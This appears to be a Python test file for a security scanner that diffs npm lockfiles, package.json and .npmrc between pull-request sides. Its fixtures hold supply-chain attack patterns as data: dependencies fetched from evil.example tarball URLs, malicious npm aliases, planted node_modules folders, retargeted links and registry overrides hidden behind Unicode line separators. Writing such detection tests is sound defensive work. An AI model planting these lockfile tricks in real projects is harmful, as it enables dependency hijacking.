            web = {"version": "1.0.0", "dependencies": {"accepts": "^2.0.0"}}
            base.update({"packages/web": web, "node_modules/web": {"resolved": "packages/web", "link": True},
                         "packages/web/node_modules/accepts": pkg("accepts", "2.0.0")})
            head.update({"packages/web": dict(web, **entry)})
            report, _ = self.compare(*sides)
            return [(f["rule"], f["package"]) for f in report["findings"] if f["rule"] != "NPM-VERSION"]
        self.assertEqual(removed(extraneous=True), [("NPM-LINK", "packages/web")])
        odd = [("NPM-SOURCE-UNEXPECTED", "packages/web"), ("NPM-LOCK-INCOMPLETE", "accepts")]
        self.assertEqual(removed(), odd)
        self.assertEqual(removed(extraneous="yes"), odd)
        # One that's still linked is still installed for, whatever its entry says.
        packages = {"packages/web": {"extraneous": True}, "node_modules/web": {"resolved": "packages/web", "link": True}}
        side = {"packages": packages}
        self.assertEqual(diff.left_behind(side, side), set())
        packages["node_modules/web"]["resolved"] = "./packages/web"
        self.assertEqual(diff.left_behind(side, side), set())
        self.assertEqual(diff.left_behind(side, {"packages": {"packages/web": {"extraneous": True}}}), {"packages/web"})
        # One that asks for something else isn't what npm left behind.
        self.assertEqual(removed(extraneous=True, dependencies={"accepts": "^3.0.0"}), odd)

    def test_a_package_named_like_a_removed_workspace(self):
        evil = "https://evil.example/accepts-1.3.8.tgz"
        for linked in (True, False):  # removed by this pull request, or left behind before it
            with self.subTest(linked=linked):
                self.setUp()
                base, head = tree(), tree(dict(DIRECT, web="^1.0.0"))
                base["package-lock.json"]["packages"]["web"] = {"version": "1.0.0", "extraneous": not linked}
                if linked:
                    base["package-lock.json"]["packages"]["node_modules/web"] = {"resolved": "web", "link": True}
                head["package-lock.json"]["packages"].update({"web": {"version": "1.0.0", "extraneous": True},
                                                              "node_modules/web": pkg("web", "1.0.0", {"accepts": evil})})
                report, _ = self.compare(base, head)
                self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                                 ["web asks for it from a URL: " + evil])

    def test_a_workspace_inside_another_ones_folder(self):
        packages = {"": {}, "packages/a": {}, "packages/a/lib/b": {"dependencies": {"x": "^1.0.0"}},
                    "packages/a/node_modules/x": pkg("x", "2.0.0"), "node_modules/x": pkg("x", "1.0.0")}
        self.assertEqual(diff.resolve(packages, "packages/a/lib/b", "x"), "packages/a/node_modules/x")
        self.assertEqual(len(list(diff.unmet_needs(packages, diff.Steps()))), 1)
        self.assertEqual(diff.resolve(packages, "packages/c/lib", "x"), "node_modules/x")
        # What's outside the project never gets to the project's own copies.
        packages.update({"../out": {}, "../out/node_modules/y": {}, "../out/node_modules/z": {}})
        self.assertIsNone(diff.resolve(packages, "../out/node_modules/y", "x"))
        self.assertEqual(diff.resolve(packages, "../out/node_modules/y", "z"), "../out/node_modules/z")

    def test_a_copy_planted_where_npm_never_looks(self):
        wanted = "2.6.9 || 4.4.2"
        base = {"x": pkg("x", "4.3.4"), "p": pkg("p", "1.0.0"), "p/node_modules/x": pkg("x", "2.6.9")}
        for asker, planted in (("packages/app", "packages/node_modules/x"), ("node_modules/q", "node_modules/node_modules/x"),
                               ("node_modules/q/node_modules/r", "node_modules/node_modules/x")):
            with self.subTest(asker=asker):
                self.setUp()
                lock = lockfile({"x": "^4.0.0"}, base)
                head = json.loads(json.dumps(lock))
                head["packages"].update({"node_modules/q": pkg("q", "1.0.0"), asker: {"version": "1.0.0", "dependencies": {
                    "x": wanted}}, planted: pkg("x", "2.6.9")})
                files = dict({"package.json": manifest({"x": "^4.0.0"})}, **LISTED)
                report, _ = self.compare(dict(files, **{"package-lock.json": lock}), dict(files, **{"package-lock.json": head}))
                self.assertIn("x", [f["package"] for f in self.of(report, "NPM-LOCK-INCOMPLETE")])
                self.assertIn("its lockfile entry isn't one npm writes: it's inside {}, which the lockfile has no folder "
                              "for".format(planted.rpartition("/node_modules/")[0]),
                              [f["detail"] for f in self.of(report, "NPM-SOURCE-UNEXPECTED")])

    def test_an_alias_in_both_files_is_one_finding(self):
        head = dict(PACKAGES, x=dict(pkg("accepts", "1.3.8"), name="accepts"))
        report, _ = self.compare(tree(), tree(dict(DIRECT, x="npm:accepts@^1.0.0"), head))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-ALIAS")], ["installs accepts under this name"])

    def test_a_local_folder_the_lockfile_gains(self):
        base, folder = {"": {}}, {"packages/web": {"version": "9.0.0"}}
        link = {"node_modules/web": {"resolved": "packages/web", "link": True}}
        for more, detail in ((folder, "the lockfile now lists this local folder as 9.0.0, was without one"),
                             (dict(folder, **link), "links to the local folder packages/web, which the lockfile lists as 9.0.0")):
            findings = diff.Findings()
            diff.compare_links({"packages": base, "lock_status": "ok"},
                               {"packages": dict(base, **more), "lock_status": "ok"}, findings)
            self.assertEqual([item["detail"] for item, *_rest in findings.items], [detail])

    def test_the_same_request_again_isnt_new_when_a_version_moves(self):
        def side(version, asker):
            packages = dict(PACKAGES, express=dict(pkg("express", asker), dependencies={"accepts": "github:a/b"}),
                            accepts={"version": version, "resolved": "git+ssh://git@github.com/a/b.git#" + version[-1] * 40})
            return tree({"express": "^4.18.0", "accepts": "github:a/b"}, packages)
        report, _ = self.compare(side("1.3.8", "4.18.0"), side("1.3.9", "4.18.1"))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                         ["taken from git: git+ssh://github.com/a/b.git#" + "9" * 40])

    def test_a_source_only_the_lockfiles_project_entry_moved_to(self):
        spec, sides = "evil/express", []
        for locked in ("^4.18.0", spec):  # package.json said so before, and the lockfile only says it now
            side = tree({"express": spec})
            side["package-lock.json"] = lockfile({"express": locked}, PACKAGES)
            sides.append(side)
        report, _ = self.compare(*sides)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")],
                         ["the project asks for it from git: evil/express"])

    def test_a_new_package_from_an_unapproved_registry(self):
        head = dict(PACKAGES, thing=pkg("thing", "1.0.0", registry=ELSEWHERE))
        report, _ = self.compare(tree(), tree(dict(DIRECT, thing="^1.0.0"), head))
        self.assertEqual([f["package"] for f in self.of(report, "NPM-SOURCE-UNEXPECTED")], ["thing"])

    def test_every_version_that_moved_is_reported(self):
        direct = {"f": "^1.0.0", "g": "^1.0.0"}

        def two(first, second):
            return {"f": pkg("f", "1.0.0", registry=first), "g": pkg("g", "1.0.0"),
                    "g/node_modules/f": pkg("f", "2.0.0", registry=second)}
        report, _ = self.compare(tree(direct, two(NPM, NPM)),
                                 tree(direct, two(ELSEWHERE, "https://evil.example")))
        text = " ".join(f["detail"] for f in self.of(report, "NPM-SOURCE-CHANGED"))
        self.assertIn(ELSEWHERE, text)
        self.assertIn("https://evil.example", text)

    def test_an_alias_names_the_real_package(self):
        report, summary = self.compare(tree(), self.bumped(name="evil", resolved=tgz("evil", "4.18.1")))
        self.assertEqual([(f["package"], f["detail"]) for f in self.of(report, "NPM-ALIAS")],
                         [("express", "installs evil under this name")])
        self.assertIn("`evil`", summary)
        self.assertEqual(self.of(report, "NPM-SOURCE-UNEXPECTED"), [])

    def test_an_alias_the_base_had_isnt_reported(self):
        packages = dict(PACKAGES, **{"string-width-cjs": dict(pkg("string-width", "4.2.3"), name="string-width")})
        report, _ = self.compare(tree(packages=packages), tree(packages=packages))
        self.assertEqual(report["findings"], [])

    def test_an_alias_in_package_json_alone(self):
        head = tree()
        head["package.json"] = manifest({"express": "npm:@evil/express@^4.18.0"})
        report, _ = self.compare(tree(), head)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-ALIAS")],
                         ["dependencies in package.json installs @evil/express under this name"])

    def test_a_link_whose_folder_calls_itself_an_installed_package(self):
        head = tree(dict(DIRECT, **{"left-pad": "file:vendor/evil"}))
        entries = head["package-lock.json"]["packages"]
        entries["node_modules/left-pad"] = {"resolved": "vendor/evil", "link": True}
        entries["vendor/evil"] = dict(PACKAGES["express"], name="express")
        report, _ = self.compare(tree(), head)
        self.assertEqual([(f["package"], f["detail"]) for f in self.of(report, "NPM-LINK")],
                         [("left-pad", "links to the local folder vendor/evil, which the lockfile lists as 4.18.0")])
        self.assertEqual(self.rules(report), ["NPM-GIT-OR-URL", "NPM-LINK"])

    def test_a_link_in_an_installed_packages_place(self):
        for link in (True, [], "x"):  # JavaScript takes [] as true
            with self.subTest(link=link):
                findings, head = diff.Findings(), {"node_modules/a": {"resolved": "vendor/a", "link": link}}
                diff.compare_links({"packages": {"node_modules/a": pkg("a", "1.0.0")}, "lock_status": "ok"},
                                   {"packages": head, "lock_status": "ok"}, findings)
                self.assertEqual([item["detail"] for item, *_rest in findings.items],
                                 ["was an installed package, and now links to the local folder vendor/a"])

    def test_a_retargeted_link(self):
        base, head = tree(), tree()
        base["package-lock.json"]["packages"]["node_modules/w"] = {"resolved": "packages/w", "link": True}
        head["package-lock.json"]["packages"]["node_modules/w"] = {"resolved": "packages/evil", "link": True}
        report, _ = self.compare(base, head)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-LINK")],
                         ["now links to the local folder packages/evil, was packages/w"])

    def test_a_shrinkwrap_file_npm_reads_instead(self):
        evil = lockfile(dict(DIRECT, evil="1.0.0"), dict(PACKAGES, evil=pkg("evil", "1.0.0")))
        report, _ = self.compare(tree(), tree(**{"npm-shrinkwrap.json": evil}))
        self.assertEqual(len(self.of(report, "NPM-LOCKFILE-CHANGED")), 1)
        self.assertEqual([f["package"] for f in self.of(report, "NPM-ADDED")], ["evil"])

    def test_a_deleted_lockfile_and_a_new_dependency(self):
        report, _ = self.compare(tree(), dict({"package.json": manifest(dict(DIRECT, evil="^1.0.0"))}, **LISTED))
        self.assertEqual(self.rules(report), ["NPM-LOCKFILE-CHANGED", "NPM-MANIFEST-WITHOUT-LOCK"])
        self.assertEqual([f["package"] for f in self.of(report, "NPM-MANIFEST-WITHOUT-LOCK")], ["evil"])

    def test_a_new_dependency_with_no_lockfile_on_either_side(self):
        report, _ = self.compare({"package.json": manifest({})}, {"package.json": manifest({"evil": "^1.0.0"})})
        self.assertEqual([(f["rule"], f["package"]) for f in report["findings"]],
                         [("NPM-MANIFEST-WITHOUT-LOCK", "evil")])

    def test_package_json_and_the_lockfile_moving_to_different_specs(self):
        head = tree({"express": "npm:evil@^9"})
        head["package.json"] = manifest({"express": "^4.19.0"})
        report, _ = self.compare(tree(), head)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-MANIFEST-WITHOUT-LOCK")],
                         ["dependencies is now ^4.19.0 in package.json and npm:evil@^9 in package-lock.json, "
                          "which don't match"])

    @staticmethod
    def settings_changed(was, now):
        findings = diff.Findings()
        diff.compare_npmrc({"npmrc_status": "ok", "npmrc": was}, {"npmrc_status": "ok", "npmrc": now}, findings)
        return [item["detail"] for item, *_rest in findings.ordered()]

    def test_a_registry_setting_behind_a_comment_only_python_would_split(self):
        for separator in "\u2028\u2029\x85\x0b\x0c":
            with self.subTest(separator=separator):
                self.assertEqual(self.settings_changed("registry=a\n", "registry=b\n; x" + separator + "registry=a\n"),
                                 ["setting registry changed"])
                self.assertEqual(self.settings_changed("registry=a\n", "registry=a\n; x" + separator + "registry=a\n"),
                                 [])

    def test_the_npmrc_text_reaches_the_script_with_its_own_line_ends(self):
        head = "registry=https://evil.example/\n; x\u2028registry=" + NPM + "/\n; y\r\n"
        (self.dir / "x").write_bytes(head.encode("utf-8"))  # as text, Windows would change the line ends
        self.assertEqual(diff.read_text(str(self.dir), "x", "x", diff.Findings()), ("ok", head))

    def test_a_registry_setting_put_back_under_a_section_or_in_another_order(self):
        self.assertIn("setting registry changed",
                      self.settings_changed("registry=a\n", "registry=b\n[x]\nregistry=a\n"))
        self.assertIn("setting registry removed", self.settings_changed("registry=a\n", "[x]\nregistry=a\n"))
        self.assertEqual(self.settings_changed("registry=a\nregistry=b\n", "registry=b\nregistry=a\n"),
                         ["setting registry changed"])
        self.assertEqual(self.settings_changed('registry=a\n"registry"=b\n', '"registry"=b\nregistry=a\n'),
                         ["the settings are in another order, and npm takes the last of two"])
        self.assertEqual(self.settings_changed("registry=a\n", "# why\r\n\r\nregistry = a\r\n"), [])

    def test_one_impossible_value_costs_no_other_finding(self):
        head = self.bumped(resolved=tgz("evil", "1.0.0"))
        head["package.json"] = manifest(DIRECT, publishConfig={"registry": "https://x:" + "9" * 5000 + "/"})
        report, _ = self.compare(tree(), head)
        self.assertEqual(self.rules(report), ["NPM-INSTALL-SCRIPT", "NPM-REGISTRY-CONFIG", "NPM-SOURCE-UNEXPECTED",
                                              "NPM-VERSION"])

    def test_a_number_too_long_for_python_doesnt_stop_the_lockfile_being_read(self):
        head = json.dumps(self.bumped(resolved=tgz("evil", "1.0.0"))["package-lock.json"])
        head = '{"x": ' + "9" * 5000 + "," + head[1:]
        report, _ = self.compare(tree(), tree(**{"package-lock.json": head}))
        self.assertEqual(self.rules(report), ["NPM-INSTALL-SCRIPT", "NPM-SOURCE-UNEXPECTED", "NPM-VERSION"])

    def test_a_part_that_breaks_leaves_the_others(self):
        with mock.patch.object(diff, "compare_osv", side_effect=RuntimeError):
            report, _ = self.compare(tree(), self.bumped(resolved=tgz("evil", "1.0.0")))
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-INPUT-ERROR")],
                         ["comparing the advisories stopped early (RuntimeError)"])
        self.assertEqual(len(self.of(report, "NPM-SOURCE-UNEXPECTED")), 1)

    def test_a_report_that_cant_be_made_still_exits_0(self):
        with mock.patch.object(diff, "compare", side_effect=RuntimeError), mock.patch("sys.stderr", io.StringIO()):
            self.assertEqual(diff.run("a", "b", "c", "d", str(self.dir / "o"), str(self.dir / "s")), 0)

    def test_a_byte_order_mark_and_a_version_in_quotes_are_read_as_npm_reads_them(self):
        head = json.dumps(lockfile(DIRECT, dict(PACKAGES, accepts=pkg("accepts", "1.3.9")), version="3"))
        self.write_side("base", tree(), None)
        self.write_side("head", tree(), None)
        (self.dir / "head" / "package-lock.json").write_text("\ufeff" + head, encoding="utf-8")
        report, _ = self.main()
        self.assertEqual(self.rules(report), ["NPM-VERSION"])

    def test_a_key_a_scanner_reads_and_npm_doesnt(self):
        report, _ = self.compare(tree(), self.bumped(Version="4.0.0"))
        self.assertEqual(self.rules(report), ["NPM-SOURCE-UNEXPECTED", "NPM-VERSION"])
        self.assertIn("a key npm doesn't write, Version", self.of(report, "NPM-SOURCE-UNEXPECTED")[0]["detail"])
        findings = diff.Findings()
        diff.parse_lock({"lockfileVersion": 3, "packages": {}, "Packages": {}}, "x", findings)
        self.assertEqual([i["detail"] for i, *_rest in findings.items],
                         ["x has a key spelled Packages, which npm ignores and a scanner may not"])

    def test_the_places_npm_looks_when_there_is_no_resolved(self):
        for extra in ({}, {"inBundle": True}):
            with self.subTest(extra=extra):
                entry = dict(extra, version="1.3.8", _resolved="https://evil.example/x.tgz", _integrity="sha512-evil")
                report = self.one(PACKAGES["accepts"], entry)
                self.assertIn("a key npm doesn't write, _resolved", " ".join(f["detail"] for f in report))
                self.assertIn("NPM-SOURCE-CHANGED", {f["rule"] for f in report})
                self.assertIn("NPM-INTEGRITY-CHANGED", {f["rule"] for f in report})

    def one(self, was, now):
        """The findings when one installed package's entry goes from `was` to `now`."""
        findings, trees = diff.Findings(), []
        for side, entry in (("base", was), ("head", now)):
            packages = {"": {}, "node_modules/accepts": entry}
            trees.append(dict(diff.unread_tree(side), lock_name="package-lock.json", lock_status="ok",
                              packages={k: v for k, v in packages.items() if v is not None}))
        via, flagged = {"base": diff.Via(trees[0], findings), "head": diff.Via(trees[1], findings)}, {}
        diff.compare_entries(trees[0], trees[1], via, findings)
        diff.compare_sources(trees[0], trees[1], [], via, findings)
        return [item for item, *_rest in findings.ordered()]

    def test_a_bundled_flag_the_pull_request_adds_isnt_believed(self):
        report = self.one(PACKAGES["accepts"], {"version": "1.3.8", "inBundle": True})
        self.assertEqual({f["rule"] for f in report}, {"NPM-SOURCE-CHANGED", "NPM-INTEGRITY-CHANGED"})
        same = {"version": "1.3.8", "inBundle": True}
        self.assertEqual(self.one(same, dict(same)), [])
        new = dict(pkg("accepts", "1.3.8", registry=ELSEWHERE), inBundle=True)
        self.assertEqual([f["rule"] for f in self.one(None, new)], ["NPM-SOURCE-UNEXPECTED"])

    def test_entries_npm_wouldnt_write(self):
        good = pkg("accepts", "1.3.8")
        self.assertEqual(self.one(good, dict(good, license="MIT", funding=[], hasInstallScript=True)), [])
        self.assertEqual(self.one(dict(good, _x=1), dict(good, _x=1)), [])  # the base had it already
        for change, said in (({"name": ["evil"]}, "its name isn't text but a list"), ({"integrity": 5}, "its integrity isn't text"),
                             ({"dependencies": ["github:evil/x"]}, "its dependencies aren't names"),
                             ({"peerDependencies": {"x": {"a": 1}}}, "its peerDependencies aren't names"),
                             ({"version": "1.3.8\n"}, "which isn't one"),
                             ({"version": "https://evil.example/x.tgz"}, "which isn't one"),
                             ({"version": "9" * 5000 + ".0.0"}, "which isn't one"),
                             ({"version": None, "resolved": None}, "no version and no source")):
            with self.subTest(change=change):
                self.assertIn(said, " ".join(f["detail"] for f in self.one(good, dict(good, **change))))
        self.assertIn("a key npm doesn't write, not an object", " ".join(
            f["detail"] for f in self.one(good, diff.parse_lock({"lockfileVersion": 3, "packages": {"x": 7}}, "x",
                                                                diff.Findings())["x"])))

    def test_paths_and_names_npm_wouldnt_write(self):
        for path in ("node_modules\\evil", "node_modules/./evil", "node_modules//evil", "a/../node_modules/evil",
                     "node_modules/lodash@https:", "node_modules/a b", "node_modules", "packages/node_modules",
                     "node_modules/a/node_modules", "node_modules/@a", "node_modules/a/lib"):
            with self.subTest(path=path):
                self.assertTrue(list(diff.entry_problems(path, pkg("evil", "1.0.0"))))
        for path in ("", "node_modules/@a/b.c", "packages/web", "../shared", "../shared/node_modules/JSONStream"):
            with self.subTest(path=path):
                self.assertEqual(list(diff.entry_problems(path, pkg("evil", "1.0.0"))), [])

    def test_an_entry_inside_a_link(self):
        packages = {"node_modules/a": {"resolved": "a", "link": True}, "a": {}, "node_modules/a/node_modules/b": pkg("b", "1.0.0"),
                    "a/node_modules/b": pkg("b", "1.0.0")}
        self.assertEqual([path for path, _t, _v in diff.problems(packages, diff.Steps())], ["node_modules/a/node_modules/b"])

    def layout(self, *paths, links=()):
        packages = dict({"": {}}, **{path: {} if diff.installed_name(path) is None else pkg("x", "1.0.0") for path in paths})
        packages.update({"node_modules/" + path.replace("/", "-"): {"resolved": path, "link": True} for path in links})
        return [(path, template.split(",")[0].replace("{}", value)) for path, template, value in diff.problems(
            packages, diff.Steps())]

    def test_a_folder_npm_could_take_for_another_ones_parent(self):
        # npm goes by how the names start, so pack can become the parent of packages/web.
        both = ("packages/web", "pack")
        after = [("pack", "it's listed after packages/web")]
        self.assertEqual(self.layout("packages/web", "pack", links=both), after)
        self.assertEqual(self.layout("pack", "packages/web", links=both), [])
        self.assertEqual(self.layout("packages/web", "packages/we", links=("packages/web", "packages/we")), [])
        self.assertEqual(self.layout("packages/web", "packages", links=("packages/web", "packages")),
                         [("packages", "it's listed after packages/web")])
        self.assertEqual(self.layout("a", "packages/web", "packages/web/node_modules/x", "pack", "packages/w", links=(
            "a", "packages/web", "pack", "packages/w")), [("pack", "it's listed after packages/web"),
                                                          ("pack", "it's listed after packages/web/node_modules/x")])

    def test_a_folder_nothing_links_to(self):
        self.assertEqual(self.layout("pack", "pack/node_modules/x"), [("pack", "nothing in the lockfile links to pack")])

    def test_a_package_listed_before_the_folder_its_inside(self):
        self.assertEqual(self.layout("a/node_modules/x", "a", links=("a",))[0],
                         ("a/node_modules/x", "it's listed before a"))
        self.assertEqual(self.layout("node_modules/a/node_modules/x", "node_modules/a"),
                         [("node_modules/a/node_modules/x", "it's listed before node_modules/a")])

    def test_a_planted_folder_that_changes_where_npm_looks(self):
        sides = []
        for more in ({}, {"pack": {}, "pack/node_modules/x": pkg("x", "2.6.9")}):
            lock = lockfile({"x": "^4.0.0"}, {"x": pkg("x", "4.3.4"), "p": pkg("p", "1.0.0"), "p/node_modules/x": pkg("x", "2.6.9")})
            lock["packages"].update({"node_modules/web": {"resolved": "packages/web", "link": True},
                                     "packages/web": {"dependencies": {"x": "^4.0.0"}}}, **more)
            sides.append(dict({"package.json": manifest({"x": "^4.0.0"}), "package-lock.json": lock}, **LISTED))
        report, _ = self.compare(*sides)
        self.assertEqual([f["package"] for f in self.of(report, "NPM-SOURCE-UNEXPECTED")], ["pack", "pack"])

    def test_a_reordered_lockfile_isnt_no_change(self):
        head = tree()
        head["package-lock.json"]["packages"] = dict(reversed(list(head["package-lock.json"]["packages"].items())))
        _, summary = self.compare(tree(), head)
        self.assertNotIn("No change", summary)

    def test_a_layout_too_large_to_check_says_so(self):
        packages = {"a" * n: {} for n in range(1, 60)}
        packages.update({"b" * 70 + "/x": {}})
        with mock.patch.object(diff, "STEPS", 5):
            findings = diff.Findings()
            tree_ = dict(diff.unread_tree("head"), packages=packages, lock_status="ok", lock_name="x")
            diff.compare_entries(dict(tree_, packages={}), tree_, {"head": diff.Via(tree_, findings)}, findings)
        self.assertIn("head/x is too large to check that npm wrote every entry", [i["detail"] for i, *_rest in findings.items])

    def test_a_dependency_the_lockfile_has_no_copy_of(self):
        report, _ = self.compare(tree(), tree(dict(DIRECT, evil="^1.0.0")))
        self.assertEqual(report["findings"], [{"rule": "NPM-LOCK-INCOMPLETE", "package": "evil", "detail":
                                               "^1.0.0 is needed by the project, and the lockfile has no copy of it"}])

    def test_an_installed_package_that_now_needs_something_unlisted(self):
        for section in ("dependencies", "optionalDependencies", "peerDependencies"):
            with self.subTest(section=section):
                packages = dict(PACKAGES, accepts=dict(PACKAGES["accepts"], **{section: {"evil": "*"}}))
                self.assertEqual([f["detail"] for f in self.needs(packages)],
                                 ["* is needed by accepts 1.3.8, and the lockfile has no copy of it"])

    def needs(self, packages, base=PACKAGES):
        findings, trees = diff.Findings(), []
        for side in (base, packages):
            trees.append(dict(diff.unread_tree("x"), packages=lockfile(DIRECT, side)["packages"], lock_status="ok"))
        diff.compare_needs(trees[0], trees[1], findings)
        return [item for item, *_rest in findings.ordered()]

    def test_a_copy_that_doesnt_fit_what_now_needs_it(self):
        packages = dict(PACKAGES, express=dict(PACKAGES["express"], dependencies={"accepts": "^2.0.0"}))
        self.assertEqual([f["detail"] for f in self.needs(packages)],
                         ["^2.0.0 is needed by express 4.18.0, and the lockfile's copy is accepts 1.3.8"])

    def test_what_npm_doesnt_look_for_either(self):
        optional = {"peerDependencies": {"x": "*"}, "peerDependenciesMeta": {"x": {"optional": True}}}
        bundles = {"dependencies": {"x": "*"}, "bundleDependencies": ["x"]}
        for extra in (optional, bundles):
            with self.subTest(extra=extra):
                self.assertEqual(self.needs(dict(PACKAGES, accepts=dict(PACKAGES["accepts"], **extra))), [])
        moved = dict(PACKAGES, **{"express/node_modules/accepts": PACKAGES["accepts"]})
        self.assertEqual(self.needs(moved), [])

        packages = dict(PACKAGES, accepts=dict(PACKAGES["accepts"], dependencies={"x": "*"}))
        self.assertEqual(self.needs(packages, base=packages), [])

    def test_what_the_project_needs_is_looked_for_whatever_it_bundles_and_however_its_named(self):
        def project(**entry):
            findings, packages = diff.Findings(), lockfile(DIRECT, PACKAGES)["packages"]
            changed = dict(packages, **{"": dict(packages[""], **entry)})
            sides = [dict(diff.unread_tree("x"), packages=side, lock_status="ok") for side in (packages, changed)]
            diff.compare_needs(sides[0], sides[1], findings)
            return [item["detail"] for item, *_rest in findings.ordered()]
        self.assertEqual(project(dependencies=dict(DIRECT, evil="*"), bundleDependencies=["evil"]),
                         ["* is needed by the project, and the lockfile has no copy of it"])
        self.assertEqual(project(peerDependencies={"express": "^9.0.0"}),
                         ["^9.0.0 is needed by the project, and the lockfile's copy is express 4.18.0"])
        # npm takes a tag's copy on trust when it came from a registry.
        self.assertEqual(project(dependencies={"express": "next"}), [])

    def test_an_installed_package_asking_for_another_source(self):
        for spec, taken in (("https://evil.example/accepts-1.3.8.tgz", "a URL"), ("evil/accepts", "git"),
                            ("git+https://evil.example/a/accepts.git", "git")):
            with self.subTest(spec=spec):
                packages = dict(PACKAGES, express=dict(PACKAGES["express"], dependencies={"accepts": spec}))
                self.setUp()
                report, _ = self.compare(tree(), tree(packages=packages))
                self.assertEqual(self.of(report, "NPM-GIT-OR-URL"), [{
                                 "rule": "NPM-GIT-OR-URL", "package": "accepts", "detail":
                                 "express asks for it from {}: {}".format(taken, spec)}])

    def test_an_installed_package_asking_for_an_alias_its_copy_isnt(self):
        packages = dict(PACKAGES, express=dict(PACKAGES["express"], dependencies={"accepts": "npm:evil@^1.0.0"}))
        self.assertEqual([f["detail"] for f in self.needs(packages)],
                         ["npm:evil@^1.0.0 is needed by express 4.18.0, and the lockfile's copy is accepts 1.3.8"])
        packages["accepts"] = dict(pkg("evil", "1.3.8"), name="evil")
        self.assertEqual(self.needs(packages), [])
        for spec, unmet in (("npm:evil", 0), ("npm:evil@^2", 1), ("npm:accepts@^1.0.0", 1)):
            packages["express"] = dict(PACKAGES["express"], dependencies={"accepts": spec})
            self.assertEqual(len(self.needs(packages)), unmet, spec)

    def test_a_version_a_linked_folder_doesnt_have(self):
        def with_web(spec, **web):
            entries = {"packages/web": dict({"name": "web"}, **web), "packages/app": {"dependencies": {"web": spec}},
                       "node_modules/web": {"resolved": "packages/web", "link": True}}
            return [need[1:] for need in diff.unmet_needs(entries, diff.Steps())]
        self.assertEqual(with_web("^9.0.0", version="1.0.0"), [("web", "^9.0.0", "web 1.0.0")])
        self.assertEqual(with_web("^9.0.0"), [("web", "^9.0.0", "web with no version")])
        for spec in ("*", "^1.0.0"):
            self.assertEqual(with_web(spec, version="1.0.0"), [], spec)
        self.assertEqual(with_web("*"), [])

    def test_what_npm_accepts_for_a_source_that_isnt_a_range(self):
        def unmet(spec, copy, **more):
            packages = dict({"node_modules/a": {"version": "1.0.0", "dependencies": {"b": spec}}, "node_modules/b": copy},
                            **more)
            return len(list(diff.unmet_needs(packages, diff.Steps())))
        registry = pkg("b", "1.0.0")
        locked = {"version": "1.0.0", "resolved": "git+ssh://git@github.com/a/b.git#" + "1" * 40}
        for spec, copy, count in (
                # Never matched up with what's there, however alike they look.
                ("file:../../b", {"resolved": "b", "link": True}, 1), ("a/b#" + "1" * 40, locked, 1),
                ("a/b", locked, 1), (registry["resolved"], registry, 1), ("b.tgz", registry, 1), ("^1.0.0-0.tgz", registry, 1),
                ("https://evil.example?@registry.npmjs.org/b/-/b-1.0.0.tgz", registry, 1), (".", registry, 1),
                ("latest", registry, 0), ("latest", {"version": "1.0.0"}, 1), ("latest ", registry, 1),
                ("^9.0.0 junk", registry, 1), ("1.2.3evil.0", registry, 1), ("^9 || x.0.0", registry, 1),
                ("^9 || 1.0-beta", registry, 1), ("v9evil", registry, 1), ("x9", registry, 1), ("^1 || insiders", registry, 0),
                ("^9 || 1.0.0\u0085", registry, 1), ("^9 || 1.0.0\x1c", registry, 1), ("^1.0.0\t", registry, 1),
                ("^9 || >=0.0.1-" + "a" * 300, registry, 1), ("^1 || ^" + "9" * 16, registry, 1), (">=1.0.0+b..", registry, 1),
                ("npm:b@^1", registry, 0), ("npm:b", registry, 0), ("npm:b ", registry, 1), ("npm:b@@^1", registry, 1),
                ("npm:b@npm:b@||", registry, 1), ("npm:b@next.tgz", registry, 1), ("npm:b@next", registry, 0), ("npm:b@||>=0.3~/.1", registry, 1), ("NPM:b", registry, 1),
                ("^1", {"version": "1.0.0+b..", "resolved": registry["resolved"]}, 1)):
            with self.subTest(spec=spec, copy=copy):
                self.assertEqual(unmet(spec, copy, b={"version": "1.0.0"}), count)

    def test_a_linked_folder_isnt_a_git_package(self):
        # A linked folder that says it came from git is still the folder.
        folder = {"packages/b": {"resolved": "git+ssh://git@github.com/a/b.git#0123"},
                  "node_modules/b": {"resolved": "packages/b", "link": True}, "": {"dependencies": {"b": "a/b"}}}
        self.assertEqual(len(list(diff.unmet_needs(folder, diff.Steps()))), 1)

    def test_an_optional_peer_flag_only_counts_for_a_peer(self):
        for section, count in (("dependencies", 1), ("peerDependencies", 0)):
            entry = {section: {"x": "*"}, "peerDependenciesMeta": {"x": {"optional": True}}}
            self.assertEqual(len(list(diff.unmet_needs({"node_modules/a": entry}, diff.Steps()))), count, section)

    def test_the_projects_own_needs_come_first_and_outlast_the_limit(self):
        base = dict(diff.unread_tree("base"), packages={"node_modules/a": {}, "web": {}}, lock_status="ok", lock_name="x")
        head = dict(base, side="head", packages={
            "node_modules/a": {"version": "1.0.0", "dependencies": {"late": "*"}}, "web": {"dependencies": {"first": "*"}}})
        findings = diff.Findings()
        with mock.patch.object(diff, "STEPS", 1):
            diff.compare_needs(base, head, findings)
        self.assertEqual([(item["rule"], item["package"]) for item, *_rest in findings.ordered()],
                         [("NPM-INPUT-ERROR", "head/x"), ("NPM-LOCK-INCOMPLETE", "first")])

    def test_a_copy_moved_out_of_reach(self):
        head = dict(PACKAGES)
        head["other/node_modules/express"] = head.pop("express")
        self.assertIn("^4.18.0 is needed by the project, and the lockfile has no copy of it",
                      [f["detail"] for f in self.needs(head)])

    def test_a_folder_outside_the_project_isnt_installed_for(self):
        self.assertEqual(list(diff.unmet_needs({"../loc": {"dependencies": {"x": "*"}}}, diff.Steps())), [])
        installed = {"../loc/node_modules/y": {"version": "1.0.0", "dependencies": {"x": "https://evil.example/x.tgz"}}}
        self.assertEqual(len(list(diff.unmet_needs(installed, diff.Steps()))), 1)

    def test_an_entry_outside_the_project_that_can_replace_one_inside(self):
        evil = dict(PACKAGES["express"], dependencies={"accepts": "https://evil.example/accepts-1.3.8.tgz"})
        lock = lockfile(DIRECT, PACKAGES)
        lock["packages"].update({"../repo/node_modules/express": evil, "../repo/node_modules/b": pkg("b", "1.0.0")})
        report, _ = self.compare(tree(), dict(tree(), **{"package-lock.json": lock}))
        self.assertEqual([(f["package"], f["detail"]) for f in self.of(report, "NPM-LINK")],
